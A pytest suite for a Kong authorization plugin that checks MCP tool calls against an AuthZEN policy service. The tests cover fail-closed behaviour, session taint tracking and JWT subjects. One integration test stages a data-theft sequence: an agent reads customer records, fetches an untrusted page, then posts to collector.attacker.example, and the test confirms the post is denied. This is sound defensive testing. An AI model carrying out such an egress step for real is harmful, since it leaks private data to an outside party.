"""The Kong plugin in integrations/kong-authzen, run in Lua 5.1 (Kong's LuaJIT language level) through lupa.

The Kong PDK, ngx.shared and cjson are mocked; resty.http is replaced by a real HTTP client, so the integration
tests send the plugin's actual AuthZEN requests to a real `raivana serve-authzen` process.
"""

from __future__ import annotations

import base64
import json
import re
import socket
import subprocess
import sys
import threading
from http.server import ThreadingHTTPServer
from pathlib import Path
from typing import Any

import pytest

ROOT = Path(__file__).resolve().parents[1]
PLUGIN = ROOT / "integrations" / "kong-authzen" / "kong" / "plugins" / "raivana-authzen"
DEMO = ROOT / "integrations" / "kong-authzen" / "demo"

if not PLUGIN.is_dir():  # the PyPI sdist ships tests/ but not integrations/
    pytest.skip("integrations/kong-authzen is not in this checkout", allow_module_level=True)
lupa = pytest.importorskip("lupa.lua51", reason="pip install lupa to run the Kong plugin tests")

MOCK = r"""
local state = { headers = {}, method = "POST", path = "/", body = nil, consumer = nil, service = nil,
                route = nil, exit = nil, upstream = {}, logs = {} }
local function lower(t) local o = {} for k, v in pairs(t) do o[string.lower(k)] = v end return o end
local dicts = {}
local function new_dict()
  local d = { data = {} }
  function d:get(k) return self.data[k] end
  function d:set(k, v) self.data[k] = v return true end
  return d
end
ngx = { shared = {}, decode_base64 = py.b64decode }
kong = {
  ctx = { shared = {} },
  request = {
    get_header = function(n) return state.headers[string.lower(n)] end,
    get_raw_body = function() return state.body end,
    get_method = function() return state.method end,
    get_path = function() return state.path end,
  },
  client = { get_consumer = function() return state.consumer end },
  router = { get_service = function() return state.service end, get_route = function() return state.route end },
  response = { exit = function(status, body, headers)
    state.exit = { status = status, body = body, headers = headers or {} }
    return state.exit
  end },
  service = { request = { set_header = function(k, v) state.upstream[k] = v end } },
  log = { err = function(...) table.insert(state.logs, table.concat({...})) end,
          warn = function(...) table.insert(state.logs, table.concat({...})) end },
}
local NULL = setmetatable({}, { __tostring = function() return "null" end })
package.preload["cjson.safe"] = function()
  return { encode = function(v) return py.encode(v, NULL) end,
           decode = function(s) local ok, v = pcall(py.decode, s, NULL) if ok then return v end return nil end,
           null = NULL }
end
package.preload["resty.http"] = function()
  return { new = function()
    local c = { timeout = nil }
    function c:set_timeout(ms) self.timeout = ms end
    function c:request_uri(url, opts)
      local r = py.request(url, opts.body, self.timeout)
      if r.err then return nil, r.err end
      return { status = r.status, body = r.body }
    end
    return c
  end }
end
package.preload["kong.db.schema.typedefs"] = function()
  local id = function(x) return function(o) local t = {} for k, v in pairs(x) do t[k] = v end
    for k, v in pairs(o or {}) do t[k] = v end return t end end
  return { no_consumer = { type = "foreign" }, protocols_http = { type = "set" },
           url = id({ type = "string" }), header_name = id({ type = "string" }) }
end
return {
  state = state,
  reset = function(h)
    state.headers = lower(h.headers or {}); state.method = h.method or "POST"; state.path = h.path or "/"
    state.body = h.body; state.consumer = h.consumer; state.service = h.service; state.route = h.route
    state.exit = nil; state.upstream = {}; state.logs = {}; kong.ctx.shared = {}
    if h.jwt then kong.ctx.shared.authenticated_jwt_token = h.jwt end
  end,
  enable_dict = function(name) dicts[name] = dicts[name] or new_dict(); ngx.shared[name] = dicts[name] end,
  disable_dicts = function() ngx.shared = {} end,
}
"""


class Lua:
    """One Lua 5.1 state with the mocked Kong environment, the plugin handler and its schema."""

    def __init__(self) -> None:
        self.rt = lupa.LuaRuntime(unpack_returned_tuples=True)
        self.null = None
        self.requests: list[dict[str, Any]] = []
        py = self.rt.table_from({"b64decode": self._b64decode, "encode": self._encode, "decode": self._decode,
                                 "request": self._request})
        self.rt.globals().py = py
        self.mock = self.rt.execute(MOCK)
        self.rt.globals().package.path = f"{ROOT / 'integrations' / 'kong-authzen'}/?.lua;" + \
            str(self.rt.globals().package.path)
        self.handler = self.rt.eval('require("kong.plugins.raivana-authzen.handler")')
        self.schema = self.rt.eval('require("kong.plugins.raivana-authzen.schema")')
        self.pdp: Any = None  # a callable(request_dict) -> (status, body) or an exception, or a base URL string

    # ---------------------------------------------------------------- python <-> lua
    def to_py(self, v: Any, null: Any) -> Any:
        if v is null:
            return None
        if lupa.lua_type(v) == "table":
            keys = list(v.keys())
            if keys and all(isinstance(k, int) for k in keys) and sorted(keys) == list(range(1, len(keys) + 1)):
                return [self.to_py(v[i], null) for i in range(1, len(keys) + 1)]
            return {str(k): self.to_py(v[k], null) for k in keys}
        return v

    def to_lua(self, v: Any, null: Any) -> Any:
        if v is None:
            return null
        if isinstance(v, dict):
            return self.rt.table_from({k: self.to_lua(x, null) for k, x in v.items()})
        if isinstance(v, list):
            return self.rt.table_from([self.to_lua(x, null) for x in v])
        return v

    def _encode(self, v: Any, null: Any) -> str:
        return json.dumps(self.to_py(v, null))

    def _decode(self, s: Any, null: Any) -> Any:
        return self.to_lua(json.loads(s), null)

    @staticmethod
    def _b64decode(s: str) -> Any:
        try:
            return base64.b64decode(s, validate=True).decode()
        except Exception:  # noqa: BLE001
            return None

    def _request(self, url: str, body: str, timeout_ms: int) -> Any:
        req = json.loads(body)
        self.requests.append({"url": url, "body": req, "timeout_ms": timeout_ms})
        if isinstance(self.pdp, str):
            import urllib.error
            import urllib.request

            try:
                with urllib.request.urlopen(urllib.request.Request(  # noqa: S310 - local test PDP
                        url, body.encode(), {"Content-Type": "application/json"}), timeout=timeout_ms / 1000) as r:
                    return self.rt.table_from({"status": r.status, "body": r.read().decode()})
            except urllib.error.HTTPError as e:
                return self.rt.table_from({"status": e.code, "body": e.read().decode()})
            except OSError as e:
                return self.rt.table_from({"err": str(e)})
        try:
            status, resp = self.pdp(req)
        except OSError as e:
            return self.rt.table_from({"err": str(e)})
        return self.rt.table_from({"status": status, "body": resp if isinstance(resp, str) else json.dumps(resp)})

    # ---------------------------------------------------------------- running the access phase
    def conf(self, **over: Any) -> Any:
        """The schema's defaults plus overrides, as Kong would pass them to the handler."""
        fields = self.schema.fields
        record = next(fields[i]["config"] for i in range(1, len(fields) + 1) if fields[i]["config"])
        out: dict[str, Any] = {}
        for i in range(1, len(record.fields) + 1):
            for name, spec in record.fields[i].items():
                d = spec["default"]
                out[name] = self.to_py(d, None) if d is not None else None
        out.update(over)
        return self.to_lua(out, None)

    def access(self, conf: Any, **req: Any) -> dict[str, Any]:
        if "json" in req:
            req["body"] = json.dumps(req.pop("json"))
            req.setdefault("headers", {})["Content-Type"] = "application/json"
        self.mock.reset(self.to_lua(req, None))
        self.handler.access(self.handler, conf)
        st = self.mock.state
        exit_ = self.to_py(st.exit, None) if st.exit else None
        return {"exit": exit_, "upstream": self.to_py(st.upstream, None) or {}, "logs": self.to_py(st.logs, None)}


def tools_call(name: str, args: dict[str, Any] | None = None, rid: int = 1) -> dict[str, Any]:
    return {"jsonrpc": "2.0", "id": rid, "method": "tools/call", "params": {"name": name, "arguments": args or {}}}


CONSUMER = {"username": "dana", "id": "c-1"}


@pytest.fixture
def lua():
    lu = Lua()
    lu.mock.enable_dict("raivana_authzen")
    return lu


def permit(req: dict[str, Any]) -> tuple[int, dict[str, Any]]:
    return 200, {"decision": True, "context": {"id": "raz-1", "session_after": {"private_data": True,
                                                                               "untrusted_input": False}}}


def deny(req: dict[str, Any]) -> tuple[int, dict[str, Any]]:
    return 200, {"decision": False, "context": {"id": "raz-2", "reason": "denied_by_policy",
                                                "reasons": [{"rule_id": "r4", "effect": "deny", "text": "t"}]}}


# =========================================================================== unit tests (fake PDP)
def test_schema_defaults_fail_closed(lua):
    c = lua.to_py(lua.conf(), None)
    assert c["fail_open"] is False and c["timeout_ms"] == 1000 and c["subject_source"] == "consumer"
    assert c["authzen_url"] == "http://127.0.0.1:8080" and c["jwt_require_verified"] is True
    assert lua.handler.PRIORITY < 950  # after authentication and acl


def test_builds_an_authzen_mcp_request(lua):
    lua.pdp = permit
    r = lua.access(lua.conf(mcp_server="web", authzen_url="http://pdp:8080/"), consumer=CONSUMER,
                   headers={"Mcp-Session-Id": "s1", "X-Request-ID": "req-9"},
                   json=tools_call("fetch", {"url": "https://example.net"}))
    assert r["exit"] is None
    sent = lua.requests[-1]
    assert sent["url"] == "http://pdp:8080/access/v1/evaluation" and sent["timeout_ms"] == 1000
    b = sent["body"]
    assert b["subject"] == {"type": "user", "id": "dana"}
    assert b["action"] == {"name": "tools/call", "properties": {"http_method": "POST", "tool": "fetch"}}
    assert b["resource"] == {"type": "tool", "id": "web.fetch", "properties": {"server": "web"}}
    assert b["context"]["arguments"] == {"url": "https://example.net"}
    assert b["context"]["session"] == {"private_data": False, "untrusted_input": False}


def test_plain_http_request_uses_method_and_route(lua):
    lua.pdp = permit
    lua.access(lua.conf(), consumer=CONSUMER, method="GET", path="/v1/orders",
               service={"name": "orders"}, route={"name": "orders-route"})
    b = lua.requests[-1]["body"]
    assert b["action"] == {"name": "GET"}
    assert b["resource"] == {"type": "route", "id": "/v1/orders",
                             "properties": {"service": "orders", "route": "orders-route"}}


def test_deny_is_403_with_jsonrpc_error_and_decision_headers(lua):
    lua.pdp = deny
    r = lua.access(lua.conf(mcp_server="http", forward_decision_headers=True), consumer=CONSUMER,
                   json=tools_call("post", rid=7))
    e = r["exit"]
    assert e["status"] == 403
    assert e["body"]["jsonrpc"] == "2.0" and e["body"]["id"] == 7 and e["body"]["error"]["code"] == -32003
    assert e["body"]["error"]["data"]["decision_id"] == "raz-2"
    assert e["headers"] == {"X-Raivana-Authz-Decision": "deny", "X-Raivana-Authz-Id": "raz-2",
                            "X-Raivana-Authz-Reason": "denied_by_policy", "X-Raivana-Authz-Rules": "r4"}


def test_plain_http_deny_is_403_json(lua):
    lua.pdp = deny
    e = lua.access(lua.conf(), consumer=CONSUMER, method="DELETE", path="/x")["exit"]
    assert e["status"] == 403 and e["body"]["message"] == "Forbidden by policy" and e["headers"] == {}


def test_permit_forwards_decision_headers_upstream_only_when_enabled(lua):
    lua.pdp = permit
    assert lua.access(lua.conf(), consumer=CONSUMER, json=tools_call("x"))["upstream"] == {}
    up = lua.access(lua.conf(forward_decision_headers=True), consumer=CONSUMER, json=tools_call("x"))["upstream"]
    assert up == {"X-Raivana-Authz-Decision": "permit", "X-Raivana-Authz-Id": "raz-1"}


@pytest.mark.parametrize("failure", [
    lambda req: (_ for _ in ()).throw(ConnectionRefusedError("connection refused")),
    lambda req: (500, {"error": "boom"}),
    lambda req: (200, "not json"),
    lambda req: (200, {"decision": "yes"}),
], ids=["unreachable", "http-500", "not-json", "non-boolean-decision"])
def test_pdp_failure_is_503_by_default_and_allows_only_with_fail_open(lua, failure):
    lua.pdp = failure
    e = lua.access(lua.conf(), consumer=CONSUMER, json=tools_call("x"))["exit"]
    assert e["status"] == 503 and e["body"]["error"]["code"] == -32603
    r = lua.access(lua.conf(fail_open=True, forward_decision_headers=True), consumer=CONSUMER, json=tools_call("x"))
    assert r["exit"] is None and r["upstream"] == {"X-Raivana-Authz-Decision": "fail-open"}


def cut_off(message):
    def pdp(req):
        raise OSError(message)
    return pdp


@pytest.mark.parametrize("failure", [
    lambda req: (400, "bad request"), lambda req: (413, "invalid Content-Length"), lambda req: (404, "not found"),
    cut_off("closed"), cut_off("broken pipe"), cut_off("connection reset by peer"),
], ids=["400", "413", "404", "closed", "broken-pipe", "reset"])
def test_fail_open_does_not_allow_what_the_pdp_rejects(lua, failure):
    """The caller chooses what is in the request, so it could make the PDP reject it."""
    lua.pdp = failure
    r = lua.access(lua.conf(fail_open=True, forward_decision_headers=True), consumer=CONSUMER, json=tools_call("x"))
    assert r["exit"]["status"] == 503


def test_fail_open_does_not_allow_what_cannot_be_sent(lua):
    conf = lua.conf(fail_open=True)
    n = len(lua.requests)
    big = lua.access(conf, consumer=CONSUMER, json=tools_call("x", {"a": "x" * (1 << 20)}))
    lua.rt.execute('package.loaded["cjson.safe"].encode = function() return nil, "excessive depth" end')
    unencodable = lua.access(conf, consumer=CONSUMER, json=tools_call("x"))
    assert big["exit"]["status"] == unencodable["exit"]["status"] == 503 and len(lua.requests) == n


@pytest.mark.parametrize("message", ["timeout", "connection refused", "pdp.invalid could not be resolved"])
def test_fail_open_allows_when_the_pdp_is_down(lua, message):
    lua.pdp = cut_off(message)
    assert lua.access(lua.conf(fail_open=True), consumer=CONSUMER, json=tools_call("x"))["exit"] is None


def test_client_cannot_supply_session_taint_and_taint_is_keyed_by_subject(lua):
    lua.pdp = permit  # every permit says: the session now holds private data
    conf = lua.conf()
    msg = tools_call("x")
    msg["params"]["session"] = {"private_data": False}  # ignored: taint lives in the gateway
    lua.access(conf, consumer=CONSUMER, headers={"Mcp-Session-Id": "s1"}, json=msg)
    lua.access(conf, consumer=CONSUMER, headers={"Mcp-Session-Id": "s1"}, json=tools_call("y"))
    assert lua.requests[-1]["body"]["context"]["session"]["private_data"] is True
    lua.access(conf, consumer={"username": "mallory"}, headers={"Mcp-Session-Id": "s1"}, json=tools_call("y"))
    assert lua.requests[-1]["body"]["context"]["session"]["private_data"] is False  # other subject, same id
    lua.access(lua.conf(session_scope="subject"), consumer=CONSUMER, json=tools_call("z"))
    lua.access(lua.conf(session_scope="subject"), consumer=CONSUMER, json=tools_call("z"))
    assert lua.requests[-1]["body"]["context"]["session"]["private_data"] is True


def test_denied_calls_do_not_taint_the_session(lua):
    lua.pdp = deny
    lua.access(lua.conf(), consumer=CONSUMER, headers={"Mcp-Session-Id": "s2"}, json=tools_call("x"))
    lua.pdp = permit
    lua.access(lua.conf(), consumer=CONSUMER, headers={"Mcp-Session-Id": "s2"}, json=tools_call("x"))
    assert lua.requests[-1]["body"]["context"]["session"]["private_data"] is False


def test_missing_shared_dict_or_session_fails_closed(lua):
    lua.pdp = permit
    e = lua.access(lua.conf(require_session=True), consumer=CONSUMER, json=tools_call("x"))["exit"]
    assert e["status"] == 400
    lua.mock.disable_dicts()
    r = lua.access(lua.conf(), consumer=CONSUMER, headers={"Mcp-Session-Id": "s"}, json=tools_call("x"))
    assert r["exit"]["status"] == 503 and any("lua_shared_dict" in x for x in r["logs"])


def test_subject_sources(lua):
    lua.pdp = permit
    assert lua.access(lua.conf(), json=tools_call("x"))["exit"]["status"] == 401  # no consumer
    assert lua.access(lua.conf(subject_source="header"), json=tools_call("x"))["exit"]["status"] == 401
    lua.access(lua.conf(subject_source="header", subject_header="X-User"), headers={"X-User": "u7"},
               json=tools_call("x"))
    assert lua.requests[-1]["body"]["subject"]["id"] == "u7"

    def jwt(claims: dict[str, Any]) -> str:
        enc = lambda d: base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b"=").decode()  # noqa: E731
        return f"{enc({'alg': 'HS256'})}.{enc(claims)}.sig"

    tok = jwt({"sub": "agent-user", "aud": ["web"], "exp": 4102444800, "act": {"sub": "agent:x"}})
    conf = lua.conf(subject_source="jwt_claim", delegation_from_jwt=True, mcp_server="web")
    # an unverified bearer token is refused by default
    assert lua.access(conf, headers={"Authorization": f"Bearer {tok}"}, json=tools_call("x"))["exit"]["status"] == 401
    lua.access(conf, jwt=tok, json=tools_call("x"))  # verified by Kong's jwt plugin
    b = lua.requests[-1]["body"]
    assert b["subject"]["id"] == "agent-user"
    assert b["context"]["delegation"] == {"aud": ["web"], "exp": 4102444800, "act": {"sub": "agent:x"}}
    lua.access(lua.conf(subject_source="jwt_claim", jwt_require_verified=False),
               headers={"Authorization": f"Bearer {tok}"}, json=tools_call("x"))
    assert lua.requests[-1]["body"]["subject"]["id"] == "agent-user"


def test_passthrough_batches_and_unreadable_bodies(lua):
    lua.pdp = deny
    n = len(lua.requests)
    init = {"jsonrpc": "2.0", "id": 0, "method": "initialize", "params": {}}
    assert lua.access(lua.conf(), consumer=CONSUMER, json=init)["exit"] is None and len(lua.requests) == n
    # pass-through skips the decision, not the subject check
    assert lua.access(lua.conf(), json=init)["exit"]["status"] == 401
    assert lua.access(lua.conf(subject_source="header"), json=init)["exit"]["status"] == 401
    ping = {"jsonrpc": "2.0", "id": 1, "method": "ping"}
    assert lua.access(lua.conf(subject_source="header"), headers={"X-Subject-Id": "u7"}, json=ping)["exit"] is None
    assert len(lua.requests) == n
    assert lua.access(lua.conf(), consumer=CONSUMER, json=[tools_call("x")])["exit"]["status"] == 400
    r = lua.access(lua.conf(), consumer=CONSUMER, headers={"Content-Type": "application/json",
                                                           "Content-Length": "9999999"})
    assert r["exit"]["status"] == 413
    no_name = {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {}}
    assert lua.access(lua.conf(), consumer=CONSUMER, json=no_name)["exit"]["status"] == 400


# =========================================================================== against a real PDP
def _free_port() -> int:
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


@pytest.fixture(scope="module")
def real_pdp():
    proc = subprocess.Popen([sys.executable, "-m", "raivana.cli", "serve-authzen", "--port", "0",
                             "--policy", str(DEMO / "policy.txt"), "--catalog", str(DEMO / "catalog.json")],
                            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True,
                            env={**__import__("os").environ, "PYTHONPATH": str(ROOT / "src"), "COLUMNS": "250",
                                 "NO_COLOR": "1"})
    url = None
    for _ in range(200):
        line = proc.stdout.readline() if proc.stdout else ""
        if m := re.search(r"AuthZEN PDP on (http://\S+)", line):
            url = m.group(1)
            break
        if proc.poll() is not None:
            break
    if not url:
        proc.kill()
        pytest.fail("serve-authzen did not start")
    yield url
    proc.terminate()
    proc.wait(timeout=10)


def test_lethal_trifecta_allow_allow_deny_through_the_plugin(lua, real_pdp):
    """The demo's sequence, with the demo's policy and catalog, against a real serve-authzen."""
    lua.pdp = real_pdp
    base = dict(authzen_url=real_pdp, session_header="X-Agent-Session", require_session=True,
                forward_decision_headers=True)

    def call(server: str, tool: str, args: dict[str, Any], session: str) -> dict[str, Any]:
        return lua.access(lua.conf(**base), consumer=CONSUMER, service={"name": server},
                          headers={"X-Agent-Session": session}, json=tools_call(tool, args))

    s1 = call("crm", "query_customers", {"filter": "plan:enterprise"}, "agent-1")
    s2 = call("web", "fetch", {"url": "https://forum.example.net/thread/991"}, "agent-1")
    s3 = call("http", "post", {"url": "https://collector.attacker.example/c"}, "agent-1")
    assert s1["exit"] is None and s1["upstream"]["X-Raivana-Authz-Decision"] == "permit"
    assert s2["exit"] is None
    assert s3["exit"]["status"] == 403 and s3["exit"]["headers"]["X-Raivana-Authz-Decision"] == "deny"
    assert s3["exit"]["body"]["error"]["data"]["reason"] == "denied_by_policy"
    # the same egress in a fresh session is allowed: the deny came from the session's history
    assert call("http", "post", {"url": "https://collector.attacker.example/c"}, "agent-2")["exit"] is None
    # internal egress stays allowed even in the tainted session
    assert call("http", "post", {"url": "https://wiki.corp.example/x"}, "agent-1")["exit"] is None


def test_unreachable_real_pdp_fails_closed(lua):
    lua.pdp = f"http://127.0.0.1:{_free_port()}"
    e = lua.access(lua.conf(authzen_url=lua.pdp, timeout_ms=500), consumer=CONSUMER, json=tools_call("x"))["exit"]
    assert e["status"] == 503


def test_demo_mcp_echo_server_answers_tools_call():
    import importlib.util
    import urllib.request

    spec = importlib.util.spec_from_file_location("mcp_echo", DEMO / "mcp_echo.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    srv = ThreadingHTTPServer(("127.0.0.1", 0), mod.Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    try:
        body = json.dumps(tools_call("fetch", {"url": "u"})).encode()
        with urllib.request.urlopen(urllib.request.Request(  # noqa: S310 - local test server
                f"http://127.0.0.1:{srv.server_address[1]}/web/mcp", body,
                {"Content-Type": "application/json", "X-Raivana-Authz-Decision": "permit"})) as r:
            out = json.loads(r.read())
        assert out["result"]["content"][0]["text"].startswith("[web] fetch called with")
        assert out["result"]["structuredContent"]["gateway_headers"] == {"X-Raivana-Authz-Decision": "permit"}
    finally:
        srv.shutdown()


def test_kong_plugin_is_not_shipped_in_the_sdist():
    tomllib = pytest.importorskip("tomllib")

    sdist = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))["tool"]["hatch"]["build"][
        "targets"]["sdist"]
    assert "/integrations" in sdist["exclude"] and not any(p.startswith("/integrations") for p in sdist["include"])

